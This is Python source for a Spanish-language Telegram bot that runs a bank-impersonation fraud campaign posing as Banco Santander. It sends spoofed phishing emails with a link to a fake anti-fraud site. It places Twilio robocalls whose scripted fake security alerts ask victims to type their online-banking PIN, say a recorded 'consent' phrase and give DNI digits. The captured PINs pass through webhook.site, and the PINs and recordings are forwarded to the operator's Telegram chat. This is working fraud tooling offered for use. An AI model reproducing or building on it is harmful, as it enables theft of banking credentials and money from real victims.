# =====================================================
# 1. IMPORTACIONES
# =====================================================
import os
import logging
import json
import random
import string
import httpx
import smtplib
import asyncio
import threading
import time
import requests
from io import BytesIO
from urllib.parse import parse_qs
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.image import MIMEImage
from dotenv import load_dotenv

load_dotenv()

from twilio.rest import Client as TwilioClient

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters

# =====================================================
# 2. CONFIGURACIÓN DEL BOT Y APIs
# =====================================================
TOKEN = os.getenv("TELEGRAM_TOKEN")
NUMVERIFY_API_KEY = os.getenv("NUMVERIFY_API_KEY")
MAILBOXLAYER_API_KEY = os.getenv("MAILBOXLAYER_API_KEY")

NUMEROS_FILE = "numeros.json"
CORREOS_FILE = "correos.json"

# SMTP
SMTP_SERVER = os.getenv("SMTP_SERVER", "smtp.gmail.com")
SMTP_PORT    = int(os.getenv("SMTP_PORT", "587"))
EMAIL_SENDER = os.getenv("EMAIL_SENDER")
EMAIL_PASSWORD = os.getenv("EMAIL_PASSWORD")
IMAGEN_PATH  = os.getenv("IMAGEN_PATH", "logo.png")
LINK_DEFAULT = os.getenv("LINK_DEFAULT", "https://departamentofraude.com/")

# TWILIO  ← rellena con tus credenciales
TWILIO_ACCOUNT_SID = os.getenv("TWILIO_ACCOUNT_SID")
TWILIO_AUTH_TOKEN  = os.getenv("TWILIO_AUTH_TOKEN")
NUMERO_TWILIO      = os.getenv("NUMERO_TWILIO")

twilio_client = TwilioClient(TWILIO_ACCOUNT_SID, TWILIO_AUTH_TOKEN)

# =====================================================
# 3. LOGGING
# =====================================================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# =====================================================
# 4. VARIABLES GLOBALES
# =====================================================
usuarios_estado = {}  # {user_id: {"accion":..., "tipo":..., "lista":..., "cantidad":..., "emails":[]}}
app        = None     # Instancia global del bot (se asigna en main)
main_loop  = None     # Event loop principal (se asigna en post_init)

# =====================================================
# 5. MENÚS
# =====================================================
def menu_principal_inline():
    botones = [
        [
            InlineKeyboardButton("LLAMADAS", callback_data="menu_llamadas"),
            InlineKeyboardButton("SMS", callback_data="menu_sms")
        ],
        [
            InlineKeyboardButton("CORREOS", callback_data="menu_correos"),
            InlineKeyboardButton("LEADS", callback_data="menu_leads")
        ],
        [
            InlineKeyboardButton("LANDING PAGE", callback_data="menu_landing")
        ]
    ]
    return InlineKeyboardMarkup(botones)

def submenu_llamadas():
    botones = [
        [InlineKeyboardButton("📱 Número nuevo", callback_data="numero_nuevo_llamadas")],
        [InlineKeyboardButton("📁 Leads", callback_data="llamadas_leads")],
        [InlineKeyboardButton("⬅ Volver", callback_data="volver_menu")]
    ]
    return InlineKeyboardMarkup(botones)

def submenu_sms():
    botones = [
        [InlineKeyboardButton("📱 Número nuevo", callback_data="numero_nuevo_sms")],
        [InlineKeyboardButton("📁 Leads", callback_data="sms_leads")],
        [InlineKeyboardButton("⬅ Volver", callback_data="volver_menu")]
    ]
    return InlineKeyboardMarkup(botones)

def submenu_correos():
    botones = [
        [InlineKeyboardButton("📧 Nuevo correo", callback_data="nuevo_correo")],
        [InlineKeyboardButton("📂 Leads", callback_data="gmail_leads")],
        [InlineKeyboardButton("⬅ Volver", callback_data="volver_menu")]
    ]
    return InlineKeyboardMarkup(botones)

def submenu_leads():
    botones = [
        [InlineKeyboardButton("📱 Números", callback_data="leads_crear_numeros")],
        [InlineKeyboardButton("📧 Correos", callback_data="leads_crear_correos")],
        [InlineKeyboardButton("🗑 Borrar leads", callback_data="leads_borrar_listas")],
        [InlineKeyboardButton("⬅ Volver", callback_data="volver_menu")]
    ]
    return InlineKeyboardMarkup(botones)

def submenu_borrar_leads():
    botones = [
        [InlineKeyboardButton("📱 Números", callback_data="borrar_numeros")],
        [InlineKeyboardButton("📧 Correos", callback_data="borrar_correos")],
        [InlineKeyboardButton("⬅ Volver", callback_data="volver_menu")]
    ]
    return InlineKeyboardMarkup(botones)

def plantillas_llamada(callback_prefix):
    """Devuelve el teclado con las tres plantillas de llamada."""
    botones = [
        [InlineKeyboardButton("🌐 Web",           callback_data=f"{callback_prefix}|1")],
        [InlineKeyboardButton("🔐 Login",          callback_data=f"{callback_prefix}|2")],
        [InlineKeyboardButton("🏦 Transferencia",  callback_data=f"{callback_prefix}|3")]
    ]
    return InlineKeyboardMarkup(botones)

def plantillas_sms(callback_prefix):
    """Devuelve el teclado con las dos plantillas de SMS."""
    botones = [
        [InlineKeyboardButton("🌐 Web",   callback_data=f"{callback_prefix}|1")],
        [InlineKeyboardButton("🔐 Login", callback_data=f"{callback_prefix}|2")]
    ]
    return InlineKeyboardMarkup(botones)

# =====================================================
# 6. COMANDOS /START y start_fake (para volver al menú)
# =====================================================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    nombre = update.effective_user.first_name
    await update.message.reply_text(
        f"Bienvenido {nombre} 🏧\nSelecciona una opción:",
        reply_markup=menu_principal_inline()
    )

async def start_fake(chat_id):
    """Envía el menú principal a un chat (usado desde hilos de polling)."""
    await app.bot.send_message(
        chat_id=chat_id,
        text="Selecciona una opción:",
        reply_markup=menu_principal_inline()
    )

# =====================================================
# 7. FUNCIONES AUXILIARES
# =====================================================
def guardar_json(file, data):
    try:
        with open(file, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
    except Exception as e:
        logging.error(f"Error guardando {file}: {e}")

def cargar_json(file):
    try:
        with open(file, "r", encoding="utf-8") as f:
            data = json.load(f)
            return data if isinstance(data, dict) else {}
    except:
        return {}

def generar_numero_es():
    prefijos = [str(i) for i in range(600, 630)]
    prefijo = random.choice(prefijos)
    numero = "".join(random.choices("0123456789", k=6))
    return f"+34{prefijo}{numero}"

def generar_correo_es():
    nombres = ["juan","maria","carlos","laura","jose","ana","francisco","lucia"]
    dominios = ["gmail.com"]
    user = random.choice(nombres) + "".join(random.choices(string.digits, k=3))
    return f"{user}@{random.choice(dominios)}"

async def validar_numero(numero):
    try:
        url = f"https://apilayer.net/api/validate?access_key={NUMVERIFY_API_KEY}&number={numero}&country_code=ES"
        async with httpx.AsyncClient() as client:
            r = await client.get(url)
            if r.status_code == 200:
                data = r.json()
                return data.get("valid", True)
    except:
        return True
    return True

async def validar_correo(email):
    try:
        url = f"https://apilayer.net/api/check?access_key={MAILBOXLAYER_API_KEY}&email={email}"
        async with httpx.AsyncClient() as client:
            r = await client.get(url)
            if r.status_code == 200:
                data = r.json()
                return data.get("format_valid", True)
    except:
        return True
    return True

# =====================================================
# 8. ENVÍO DE MÚLTIPLES CORREOS CON SMTP PERSISTENTE
# =====================================================
async def enviar_correos_multiples(emails, archivo_html):
    try:
        with open(archivo_html, "r", encoding="utf-8") as f:
            html_template = f.read()

        server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
        server.starttls()
        server.login(EMAIL_SENDER, EMAIL_PASSWORD)
        print("Conectado al servidor SMTP")

        for email in emails:
            msg = MIMEMultipart("related")
            msg["Subject"] = "Anti-fraude"
            msg["From"] = f"Santander <{EMAIL_SENDER}>"
            msg["To"] = email

            html = html_template.format(name=email.split("@")[0], link=LINK_DEFAULT)
            msg.attach(MIMEText(html, "html"))

            with open(IMAGEN_PATH, "rb") as img_file:
                img = MIMEImage(img_file.read())
                img.add_header("Content-ID", "<logo_cid>")
                img.add_header("Content-Disposition", "inline", filename="logo.png")
                msg.attach(img)

            server.sendmail(EMAIL_SENDER, email, msg.as_string())
            print(f"✅ Email enviado a {email}")

        server.quit()
        print("Todos los correos enviados correctamente")
        return True
    except Exception as e:
        print("Error enviando correos:", e)
        return False

# =====================================================
# 9. PLANTILLA SANTANDER – POLLING Y LLAMADAS (Twilio)
# =====================================================

# ── Helpers para ejecutar corutinas desde hilos ──────────────────────────────
def run_async(coro):
    """Ejecuta una corutina desde un hilo secundario usando main_loop."""
    fut = asyncio.run_coroutine_threadsafe(coro, main_loop)
    try:
        fut.result(timeout=15)
    except Exception as e:
        logger.error(f"❌ run_async: {e}")

# ── Webhook temporal en webhook.site ─────────────────────────────────────────
def crear_webhook_temporal(next_twiml: str):
    """Crea un token en webhook.site que devuelve el TwiML indicado."""
    try:
        r = requests.post(
            "https://webhook.site/token",
            json={
                "default_status": 200,
                "default_content": next_twiml,
                "default_content_type": "text/xml",
                "timeout": 0,
                "expiry": False
            },
            timeout=10
        )
        uuid = r.json().get("uuid")
        logger.info(f"🔗 Webhook.site token creado: {uuid}")
        return uuid
    except Exception as e:
        logger.error(f"❌ webhook.site crear: {e}")
        return None

def poll_digits_webhook(token_uuid: str, timeout: int = 120) -> str:
    """Espera hasta timeout segundos para obtener los dígitos del Gather de Twilio."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            r = requests.get(
                f"https://webhook.site/token/{token_uuid}/requests?sorting=newest&per_page=1",
                timeout=10
            )
            data = r.json()
            if data.get("data"):
                req = data["data"][0]
                body = req.get("content", "")
                params = parse_qs(body)
                if "Digits" in params:
                    digits = params["Digits"][0]
                    logger.info(f"🔢 Dígitos capturados: {digits}")
                    return digits
        except Exception as e:
            logger.error(f"❌ poll_digits: {e}")
        time.sleep(3)
    return "⌛ No recibidos"

# ── Polling de estado para llamadas en grupo ─────────────────────────────────
def poll_call_group(call_sids_phones, chat_id, message_id, estados_llamadas):
    """
    Consulta Twilio cada 3s para todos los números del grupo.
    Actualiza el mensaje en vivo en Telegram.
    Cuando todas terminan, envía grabaciones y menú principal.
    """
    traducciones = {
        "queued":    "🔄 En cola...",
        "initiated": "⏳ Iniciando...",
        "ringing":   "🔔 Sonando...",
        "answered":  "🗣 Contestada",
        "completed": "✅ Exitosa",
        "busy":      "📴 Línea ocupada",
        "failed":    "❌ Llamada fallida",
        "no-answer": "⌛ No contestó",
        "canceled":  "🚫 Cancelada",
    }
    terminal = {"completed", "busy", "failed", "no-answer", "canceled"}

    call_states   = {sid: None for sid, _ in call_sids_phones}
    call_duration = {sid: "0"  for sid, _ in call_sids_phones}
    ultimo_texto  = ""

    def build_text():
        texto = "📞 Estado de llamadas:\n"
        for sid, phone in call_sids_phones:
            texto += f"{phone}: {estados_llamadas.get(phone, '⏳ Iniciando...')}\n"
        return texto

    async def editar(texto):
        try:
            await app.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id, text=texto
            )
        except Exception as e:
            if "Message is not modified" not in str(e):
                logger.error(f"❌ edit_message_text: {e}")

    # ── Bucle de polling ──────────────────────────────────────────────────────
    while True:
        for call_sid, phone in call_sids_phones:
            if call_states[call_sid] in terminal:
                continue
            try:
                call_obj = twilio_client.calls(call_sid).fetch()
                estado   = call_obj.status
                duracion = str(call_obj.duration or "0")

                if estado != call_states[call_sid]:
                    call_states[call_sid]   = estado
                    call_duration[call_sid] = duracion
                    if estado == "completed":
                        estados_llamadas[phone] = f"✅ Llamada exitosa ({duracion}s)"
                    else:
                        estados_llamadas[phone] = traducciones.get(estado, estado)
                    logger.info(f"📊 {phone}: {estado}")
            except Exception as e:
                logger.error(f"❌ fetch {call_sid}: {e}")

        nuevo_texto = build_text()
        if nuevo_texto != ultimo_texto:
            ultimo_texto = nuevo_texto
            run_async(editar(nuevo_texto))

        if all(s in terminal for s in call_states.values()):
            break
        time.sleep(3)

    # ── Enviar grabaciones de llamadas contestadas ────────────────────────────
    for call_sid, phone in call_sids_phones:
        if call_states[call_sid] != "completed":
            continue
        try:
            logger.info(f"🎙 Esperando grabación de {phone}...")
            time.sleep(15)
            recordings = twilio_client.recordings.list(call_sid=call_sid, limit=1)
            if not recordings:
                logger.warning(f"⚠️ Sin grabación para {call_sid}")
                continue
            rec     = recordings[0]
            url_mp3 = f"https://api.twilio.com{rec.uri.replace('.json', '.mp3')}"
            r = requests.get(
                url_mp3,
                auth=(TWILIO_ACCOUNT_SID, TWILIO_AUTH_TOKEN),
                timeout=30
            )
            if r.status_code != 200:
                logger.error(f"❌ HTTP {r.status_code} al descargar grabación")
                continue
            audio_data = r.content

            async def _send_audio(p=phone, data=audio_data):
                await app.bot.send_audio(
                    chat_id=chat_id,
                    audio=BytesIO(data),
                    filename=f"llamada_{p}.mp3",
                    caption=f"🎙 Grabación — {p}"
                )
            run_async(_send_audio())
            logger.info(f"✅ Grabación enviada: {phone}")
        except Exception as e:
            logger.error(f"❌ Grabación {phone}: {e}")

    # ── Volver al menú ────────────────────────────────────────────────────────
    run_async(start_fake(chat_id))


# ── Iniciar llamadas en grupo (Plantilla Santander) ───────────────────────────
async def iniciar_llamadas_query(query, phones):
    chat_id = query.message.chat_id

    mensaje_voz_ssml = (
        '<break time="800ms"/>'
        '<prosody rate="95%">'
        'Hola, buenos días.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="93%">'
        'Le contactamos desde el departamento de Seguridad Digital del Banco Santander.'
        '</prosody>'
        '<break time="350ms"/>'
        '<prosody rate="92%">'
        'Le informamos que la presente llamada está siendo registrada con fines de control de calidad y seguridad.'
        '</prosody>'
        '<break time="750ms"/>'
        '<prosody rate="90%">'
        'El motivo de este aviso es que nuestro sistema de monitorización ha detectado,'
        '<break time="200ms"/>'
        'esta madrugada, una serie de accesos desde dispositivos no reconocidos en su cuenta de banca digital.'
        '</prosody>'
        '<break time="450ms"/>'
        '<prosody rate="92%">'
        'Adicionalmente, existe una transferencia pendiente de confirmación por un importe superior a novecientos euros.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="93%">'
        'Si usted no ha autorizado ninguna de estas operaciones,'
        '<break time="250ms"/>'
        'le rogamos que acceda al enlace que le acabamos de remitir por mensaje de texto'
        '<break time="150ms"/>'
        'para verificar su identidad y bloquear el acceso de forma preventiva.'
        '</prosody>'
        '<break time="600ms"/>'
        '<prosody rate="91%">'
        'Si ya ha iniciado el proceso de verificación, puede ignorar este mensaje.'
        '</prosody>'
        '<break time="400ms"/>'
        '<prosody rate="93%">'
        'Para cualquier consulta adicional, contacte con nosotros a través del número de atención al cliente'
        '<break time="150ms"/>'
        'que figura impreso en el reverso de su tarjeta.'
        '</prosody>'
        '<break time="550ms"/>'
        '<prosody rate="91%">'
        'Muchas gracias por su atención.'
        '<break time="200ms"/>'
        'Lamentamos las molestias ocasionadas.'
        '<break time="150ms"/>'
        'Que tenga un buen día.'
        '</prosody>'
        '<break time="400ms"/>'
    )

    estados_llamadas = {phone: "⏳ Iniciando..." for phone in phones}

    texto_inicial = "📞 Estado de llamadas:\n"
    for phone, estado in estados_llamadas.items():
        texto_inicial += f"{phone}: {estado}\n"

    mensaje = await app.bot.send_message(chat_id=chat_id, text=texto_inicial)

    call_sids_phones = []
    for phone in phones:
        try:
            call = await asyncio.to_thread(
                twilio_client.calls.create,
                twiml=f"""<Response>
                    <Say voice="Polly.Lucia-Neural" language="es-ES">{mensaje_voz_ssml}</Say>
                    <Pause length="1"/>
                </Response>""",
                to=phone,
                from_=NUMERO_TWILIO,
                record=True,
            )
            logger.info(f"✅ Llamada creada: SID={call.sid} -> {phone}")
            call_sids_phones.append((call.sid, phone))
        except Exception as e:
            logger.error(f"❌ Error creando llamada a {phone}: {e}")
            estados_llamadas[phone] = f"❌ Error: {e}"

    if call_sids_phones:
        t = threading.Thread(
            target=poll_call_group,
            args=(call_sids_phones, chat_id, mensaje.message_id, estados_llamadas),
            daemon=True
        )
        t.start()
    else:
        texto_err = "📞 Estado de llamadas:\n"
        for phone, est in estados_llamadas.items():
            texto_err += f"{phone}: {est}\n"
        try:
            await mensaje.edit_text(texto_err)
        except Exception:
            pass
        await start_fake(chat_id)


# ── Polling para escenario personalizado ─────────────────────────────────────
def poll_llamada_personalizada(call_sid, phone, nombre, chat_id, message_id, gather_token):
    """
    Polling para escenario personalizado:
    - Estados en vivo en Telegram
    - Captura dígitos (contraseña) vía webhook.site
    - Descarga grabación (firma digital hablada)
    - Envía resumen completo a Telegram
    """
    traducciones = {
        "queued":    "🔄 En cola...",
        "initiated": "⏳ Iniciando...",
        "ringing":   "🔔 Sonando...",
        "answered":  "🗣 Contestada",
        "completed": "✅ Completada",
        "busy":      "📴 Línea ocupada",
        "failed":    "❌ Llamada fallida",
        "no-answer": "⌛ No contestó",
        "canceled":  "🚫 Cancelada",
    }
    terminal = {"completed", "busy", "failed", "no-answer", "canceled"}
    estado_actual = None
    duracion = "0"
    ultimo_texto = ""

    def build_text(estado_str):
        return (
            f"👤 {nombre}\n"
            f"📱 {phone}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"Estado: {estado_str}"
        )

    async def editar(texto):
        try:
            await app.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id, text=texto
            )
        except Exception as e:
            if "Message is not modified" not in str(e):
                logger.error(f"❌ edit: {e}")

    # ── Polling de estado ─────────────────────────────────────────────────────
    while True:
        try:
            call_obj = twilio_client.calls(call_sid).fetch()
            estado = call_obj.status
            duracion = str(call_obj.duration or "0")
            if estado != estado_actual:
                estado_actual = estado
                texto = build_text(traducciones.get(estado, estado))
                if texto != ultimo_texto:
                    ultimo_texto = texto
                    run_async(editar(texto))
                logger.info(f"📊 Personalizado {phone}: {estado}")
        except Exception as e:
            logger.error(f"❌ fetch: {e}")
        if estado_actual in terminal:
            break
        time.sleep(3)

    # ── Capturar dígitos (contraseña tecleada) ────────────────────────────────
    digits = "❌ No contestó / No tecleó"
    if gather_token and estado_actual == "completed":
        logger.info("🔢 Esperando dígitos del Gather...")
        digits = poll_digits_webhook(gather_token, timeout=30)

    # ── Grabación (firma digital hablada) ─────────────────────────────────────
    audio_data = None
    if estado_actual == "completed":
        try:
            logger.info("🎙 Esperando grabación...")
            time.sleep(15)
            recordings = twilio_client.recordings.list(call_sid=call_sid, limit=1)
            if recordings:
                rec = recordings[0]
                url_mp3 = f"https://api.twilio.com{rec.uri.replace('.json', '.mp3')}"
                r = requests.get(
                    url_mp3,
                    auth=(TWILIO_ACCOUNT_SID, TWILIO_AUTH_TOKEN),
                    timeout=30
                )
                if r.status_code == 200:
                    audio_data = r.content
                    logger.info(f"✅ Grabación descargada para {phone}")
        except Exception as e:
            logger.error(f"❌ Grabación: {e}")

    # ── Enviar resumen a Telegram ─────────────────────────────────────────────
    async def _enviar_resultados():
        icono = "✅" if estado_actual == "completed" else "❌"
        resumen = (
            f"{icono} *Resultado escenario personalizado*\n\n"
            f"👤 Nombre: *{nombre}*\n"
            f"📱 Teléfono: `{phone}`\n"
            f"⏱ Duración: {duracion}s\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"🔑 *Contraseña tecleada:* `{digits}`\n"
            f"🖊 *Firma digital:* {'🎙 Adjunta en audio' if audio_data else '❌ No recibida'}"
        )
        await app.bot.send_message(chat_id=chat_id, text=resumen, parse_mode="Markdown")
        if audio_data:
            await app.bot.send_audio(
                chat_id=chat_id,
                audio=BytesIO(audio_data),
                filename=f"firma_{phone}.mp3",
                caption=f"🖊 Firma digital — {nombre} ({phone})"
            )

    run_async(_enviar_resultados())
    run_async(start_fake(chat_id))


# ── Llamada personalizada (Santander con Gather + grabación) ─────────────────
async def iniciar_llamada_personalizada(chat_id: int, phone: str, nombre: str):

    nombre_xml    = nombre.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    primer_nombre = nombre_xml.split()[0]

    # TwiML Fase 3: despedida tras la firma
    twiml_despedida = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="92%">'
        'Consentimiento verbal registrado correctamente.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="91%">'
        'A partir de este momento, la transferencia pendiente queda cancelada'
        '<break time="200ms"/>'
        'y el acceso a su cuenta ha sido restablecido bajo protocolo seguro.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="90%">'
        'En los próximos minutos recibirá un mensaje de texto en su teléfono móvil registrado'
        '<break time="200ms"/>'
        'con el número de referencia de la incidencia.'
        '</prosody>'
        '<break time="400ms"/>'
        '<prosody rate="92%">'
        'Le recomendamos que cambie su clave de acceso la próxima vez que inicie sesión'
        '<break time="150ms"/>'
        'desde un dispositivo de confianza.'
        '</prosody>'
        '<break time="500ms"/>'
        f'<prosody rate="91%">'
        f'Muchas gracias por su colaboración, {primer_nombre}.'
        '<break time="250ms"/>'
        'Lamentamos los inconvenientes causados.'
        '<break time="200ms"/>'
        'Que tenga un excelente día. Hasta luego.'
        '</prosody>'
        '<break time="400ms"/>'
        '</Say>'
        '<Hangup/>'
        '</Response>'
    )

    despedida_token = await asyncio.to_thread(crear_webhook_temporal, twiml_despedida)
    record_action_url = (
        f"https://webhook.site/{despedida_token}"
        if despedida_token
        else "https://demo.twilio.com/welcome/voice/"
    )

    # TwiML Fase 2: tras recibir contraseña → pedir firma de voz
    twiml_fase2 = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="92%">'
        'Perfecto.'
        '<break time="350ms"/>'
        'Su identidad ha sido verificada satisfactoriamente.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="91%">'
        'Para completar el protocolo de seguridad y cancelar las operaciones pendientes,'
        '<break time="250ms"/>'
        'necesitamos registrar su consentimiento verbal.'
        '</prosody>'
        '<break time="400ms"/>'
        '<prosody rate="90%">'
        'Esto es un requisito establecido por el Banco de España'
        '<break time="150ms"/>'
        'para la anulación de transferencias no autorizadas.'
        '</prosody>'
        '<break time="500ms"/>'
        '<prosody rate="92%">'
        'Tras escuchar el tono, diga en voz alta y con claridad:'
        '<break time="300ms"/>'
        'su nombre completo,'
        '<break time="200ms"/>'
        'seguido de la frase: autorizo la cancelación.'
        '</prosody>'
        '<break time="400ms"/>'
        '<prosody rate="91%">'
        'Cuando haya terminado, pulse la tecla almohadilla.'
        '</prosody>'
        '<break time="300ms"/>'
        '</Say>'
        f'<Record maxLength="30" playBeep="true" finishOnKey="#" trim="trim-silence"'
        f' action="{record_action_url}" method="POST"/>'
        '</Response>'
    )

    gather_token = await asyncio.to_thread(crear_webhook_temporal, twiml_fase2)
    gather_action_url = (
        f"https://webhook.site/{gather_token}"
        if gather_token
        else "https://demo.twilio.com/welcome/voice/"
    )
    if not gather_token:
        gather_token = None
        logger.warning("⚠️ webhook.site no disponible — sin captura de dígitos")

    # TwiML principal
    twiml_principal = f"""<Response>
    <Say voice="Polly.Lucia-Neural" language="es-ES">
        <break time="900ms"/>
        <prosody rate="92%">
        Buenos días, ¿hablo con {primer_nombre}?
        </prosody>
        <break time="600ms"/>
        <prosody rate="91%">
        Le llamo desde el servicio de Seguridad Digital del Banco Santander.
        </prosody>
        <break time="350ms"/>
        <prosody rate="90%">
        Le informo de que esta llamada está siendo registrada con fines de seguridad y cumplimiento normativo.
        </prosody>
        <break time="700ms"/>
        <prosody rate="89%">
        {primer_nombre}, le contactamos porque nuestro sistema de detección de fraude
        <break time="200ms"/>
        ha registrado esta madrugada, a las tres con cuarenta y siete,
        <break time="200ms"/>
        dos intentos de inicio de sesión fallidos en su banca online
        <break time="150ms"/>
        desde una dirección IP localizada fuera de España.
        </prosody>
        <break time="500ms"/>
        <prosody rate="91%">
        Asimismo, hay una transferencia saliente en estado pendiente de validación
        <break time="200ms"/>
        por un importe de ochocientos setenta euros con cincuenta céntimos.
        </prosody>
        <break time="600ms"/>
        <prosody rate="92%">
        Para proteger su cuenta y rechazar estas operaciones de forma inmediata,
        <break time="200ms"/>
        necesitamos confirmar que es usted quien está al teléfono.
        </prosody>
        <break time="500ms"/>
        <prosody rate="90%">
        Por favor, introduzca ahora su clave personal de banca digital
        <break time="200ms"/>
        usando el teclado de su teléfono,
        <break time="150ms"/>
        y cuando haya terminado pulse la tecla almohadilla.
        </prosody>
        <break time="300ms"/>
    </Say>
    <Gather numDigits="8" action="{gather_action_url}" method="POST" timeout="28" finishOnKey="#">
        <Say voice="Polly.Lucia-Neural" language="es-ES">
            <break time="300ms"/>
            <prosody rate="91%">
            Introduzca su clave de banca digital y pulse almohadilla.
            </prosody>
            <break time="200ms"/>
        </Say>
    </Gather>
    <Say voice="Polly.Lucia-Neural" language="es-ES">
        <prosody rate="92%">
        Disculpe, no hemos podido registrar su clave.
        <break time="300ms"/>
        Por favor, inténtelo de nuevo con calma.
        <break time="200ms"/>
        Introduzca los dígitos de su clave personal y pulse almohadilla al finalizar.
        </prosody>
        <break time="200ms"/>
    </Say>
    <Gather numDigits="8" action="{gather_action_url}" method="POST" timeout="28" finishOnKey="#">
        <Say voice="Polly.Lucia-Neural" language="es-ES">
            <break time="300ms"/>
            <prosody rate="91%">
            Clave de banca digital, seguida de almohadilla.
            </prosody>
            <break time="200ms"/>
        </Say>
    </Gather>
    <Say voice="Polly.Lucia-Neural" language="es-ES">
        <prosody rate="91%">
        No ha sido posible completar la verificación en este momento.
        <break time="350ms"/>
        Por su seguridad, su acceso a banca online ha quedado suspendido de forma temporal.
        <break time="400ms"/>
        Le recomendamos que se ponga en contacto con su oficina
        <break time="200ms"/>
        o llame al número de atención al cliente que figura en el reverso de su tarjeta.
        <break time="400ms"/>
        Muchas gracias, {primer_nombre}. Disculpe las molestias. Hasta luego.
        </prosody>
        <break time="300ms"/>
    </Say>
    <Hangup/>
</Response>"""

    mensaje = await app.bot.send_message(
        chat_id=chat_id,
        text=(
            f"👤 {nombre}\n"
            f"📱 {phone}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"Estado: ⏳ Iniciando..."
        )
    )

    try:
        call = await asyncio.to_thread(
            twilio_client.calls.create,
            twiml=twiml_principal,
            to=phone,
            from_=NUMERO_TWILIO,
            record=True,
        )
        logger.info(f"✅ Llamada personalizada creada: SID={call.sid} -> {phone} ({nombre})")
        t = threading.Thread(
            target=poll_llamada_personalizada,
            args=(call.sid, phone, nombre, chat_id, mensaje.message_id, gather_token),
            daemon=True
        )
        t.start()
    except Exception as e:
        logger.error(f"❌ Error llamada personalizada: {e}")
        try:
            await mensaje.edit_text(f"❌ Error al llamar a {nombre} ({phone}):\n{e}")
        except Exception:
            pass
        await start_fake(chat_id)

# ── Polling para escenario Transferencia Santander ───────────────────────────
def poll_llamada_transferencia(call_sid, phone, nombre, cbu, ref_id, chat_id, message_id, dni_token):
    """
    Polling para escenario 'Banco Santander – Alerta de seguridad':
    - Estados en vivo en Telegram
    - Captura los 4 dígitos del DNI via webhook.site (dni_token)
    - Descarga grabación (confirmación de voz)
    - Envía resumen completo a Telegram
    """
    traducciones = {
        "queued":    "🔄 En cola...",
        "initiated": "⏳ Iniciando...",
        "ringing":   "🔔 Sonando...",
        "answered":  "🗣 Contestada",
        "completed": "✅ Completada",
        "busy":      "📴 Línea ocupada",
        "failed":    "❌ Llamada fallida",
        "no-answer": "⌛ No contestó",
        "canceled":  "🚫 Cancelada",
    }
    terminal = {"completed", "busy", "failed", "no-answer", "canceled"}
    estado_actual = None
    duracion = "0"
    ultimo_texto = ""

    def build_text(estado_str):
        return (
            f"👤 {nombre}\n"
            f"📱 {phone}\n"
            f"🔢 IBAN: {cbu}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"Estado: {estado_str}"
        )

    async def editar(texto):
        try:
            await app.bot.edit_message_text(
                chat_id=chat_id, message_id=message_id,
                text=texto, parse_mode="Markdown"
            )
        except Exception as e:
            if "Message is not modified" not in str(e):
                logger.error(f"❌ edit: {e}")

    # ── Polling de estado ─────────────────────────────────────────────────────
    while True:
        try:
            call_obj = twilio_client.calls(call_sid).fetch()
            estado = call_obj.status
            duracion = str(call_obj.duration or "0")
            if estado != estado_actual:
                estado_actual = estado
                texto = build_text(traducciones.get(estado, estado))
                if texto != ultimo_texto:
                    ultimo_texto = texto
                    run_async(editar(texto))
                logger.info(f"📊 Santander {phone}: {estado}")
        except Exception as e:
            logger.error(f"❌ fetch: {e}")
        if estado_actual in terminal:
            break
        time.sleep(3)

    # ── Capturar dígitos DNI ──────────────────────────────────────────────────
    dni_digits = "❌ No introdujo dígitos / No contestó"
    if dni_token and estado_actual == "completed":
        logger.info("🔢 Esperando dígitos DNI del Gather...")
        dni_digits = poll_digits_webhook(dni_token, timeout=30)

    # ── Grabación (confirmación de voz) ───────────────────────────────────────
    audio_data = None
    if estado_actual == "completed":
        try:
            logger.info("🎙 Esperando grabación Santander...")
            time.sleep(15)
            recordings = twilio_client.recordings.list(call_sid=call_sid, limit=1)
            if recordings:
                rec = recordings[0]
                url_mp3 = f"https://api.twilio.com{rec.uri.replace('.json', '.mp3')}"
                r = requests.get(
                    url_mp3,
                    auth=(TWILIO_ACCOUNT_SID, TWILIO_AUTH_TOKEN),
                    timeout=30
                )
                if r.status_code == 200:
                    audio_data = r.content
                    logger.info(f"✅ Grabación Santander descargada para {phone}")
        except Exception as e:
            logger.error(f"❌ Grabación Santander: {e}")

    # ── Enviar resumen a Telegram ─────────────────────────────────────────────
    async def _enviar_resultados():
        icono = "✅" if estado_actual == "completed" else "❌"
        resumen = (
            f"{icono} *Resultado — Transferencia *\n\n"
            f"👤 Nombre: *{nombre}*\n"
            f"📱 Teléfono: `{phone}`\n"
            f"🔢 IBAN objetivo: `{cbu}`\n"
            f"🔖 Referencia concepto: `{ref_id}`\n"
            f"⏱ Duración: {duracion}s\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"🪪 *Últimos 4 dígitos DNI:* `{dni_digits}`\n"
            f"🎙 *Grabación de voz:* {'🎙 Adjunta en audio' if audio_data else '❌ No recibida'}"
        )
        await app.bot.send_message(chat_id=chat_id, text=resumen, parse_mode="Markdown")
        if audio_data:
            await app.bot.send_audio(
                chat_id=chat_id,
                audio=BytesIO(audio_data),
                filename=f"santander_{phone}.mp3",
                caption=f"🎙 Grabación — {nombre} ({phone})"
            )

